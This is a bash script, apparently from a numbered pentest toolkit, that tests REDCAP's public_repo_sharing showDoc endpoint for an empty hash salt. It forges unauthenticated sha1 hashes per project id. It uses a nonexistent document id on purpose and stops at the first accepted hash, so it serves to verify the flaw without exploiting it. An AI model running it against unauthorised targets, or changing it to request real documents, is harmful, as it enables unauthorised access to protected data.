#!/usr/bin/env bash
# public_repo_sharing showDoc: test each enabled project for an EMPTY salt, using a document id that
# cannot exist, so no real file is ever served. hash = sha1(pid . id . salt) with salt = "".
#   T=https://target ./11-showdoc-salt.sh                 pids from the 09 sweep ("other" lines)
#   PIDS="12 345" T=https://target ./11-showdoc-salt.sh   explicit pids
#   KEEP_GOING=1 ...                                      don't stop at the first accepted hash
# Output: $OUT/showdoc-salt.txt, and the raw response of any hit in $OUT/showdoc-hit-<pid>.txt
set -u
source "$(dirname "$0")/common.sh"
REDCAP=${REDCAP:-$T}
DOC_ID=${DOC_ID:-999999999}
DELAY=${DELAY:-1}
SWEEP="$OUT/pid-sweep-public_repo_sharing.txt"

if [[ -z ${PIDS:-} ]]; then
  [[ -f $SWEEP ]] || { echo "no PIDS given and $SWEEP not found (run 09-pid-sweep.sh for showDoc first)"; exit 1; }
  PIDS=$(grep -E '^[0-9]+ \(other' "$SWEEP" | cut -d' ' -f1 | sort -un | tr '\n' ' ')
fi
echo "projects to test: $PIDS"
echo "document id: $DOC_ID (must not exist)"
echo

: > "$OUT/showdoc-salt.txt"
for pid in $PIDS; do
  h=$(printf '%s' "${pid}${DOC_ID}" | sha1sum | cut -c1-40)
  url="$REDCAP/api/?type=module&prefix=public_repo_sharing&page=showDoc&NOAUTH&pid=$pid&id=$DOC_ID&hash=$h"
  # -L follows redirects; report where we ended up so a dropped query string is visible
  resp=$(curl -sS -L -m 20 "${EXTRA[@]}" -w '\n__META__ %{http_code} %{num_redirects} %{url_effective}' "$url" 2>&1)
  read -r _ code nred final <<< "$(grep '^__META__' <<< "$resp" | tail -1)"
  body=$(sed '/^__META__/d' <<< "$resp")

  if [[ $final != *"hash=$h"* ]]; then
    verdict="CHECK: redirect dropped the parameters (final URL: $final)"
  elif grep -qi 'incorrect file' <<< "$body"; then
    verdict="salt set (hash rejected)"
  else
    verdict="ACCEPTED: empty-salt hash passed the check"
    printf '%s\n%s\n' "$url" "$resp" > "$OUT/showdoc-hit-$pid.txt"
  fi
  snippet=$(tr -s '[:space:]' ' ' <<< "$body" | sed 's/<[^>]*>//g' | cut -c1-120)
  line="$pid  http=$code redirects=$nred  $verdict  | $snippet"
  echo "$line" | tee -a "$OUT/showdoc-salt.txt"

  if [[ $verdict == ACCEPTED* && ${KEEP_GOING:-} != 1 ]]; then
    echo; echo "stopping at first accepted hash. Raw response: $OUT/showdoc-hit-$pid.txt"
    echo "Do NOT request real document ids. This response is the proof."
    break
  fi
  sleep "$DELAY"
done
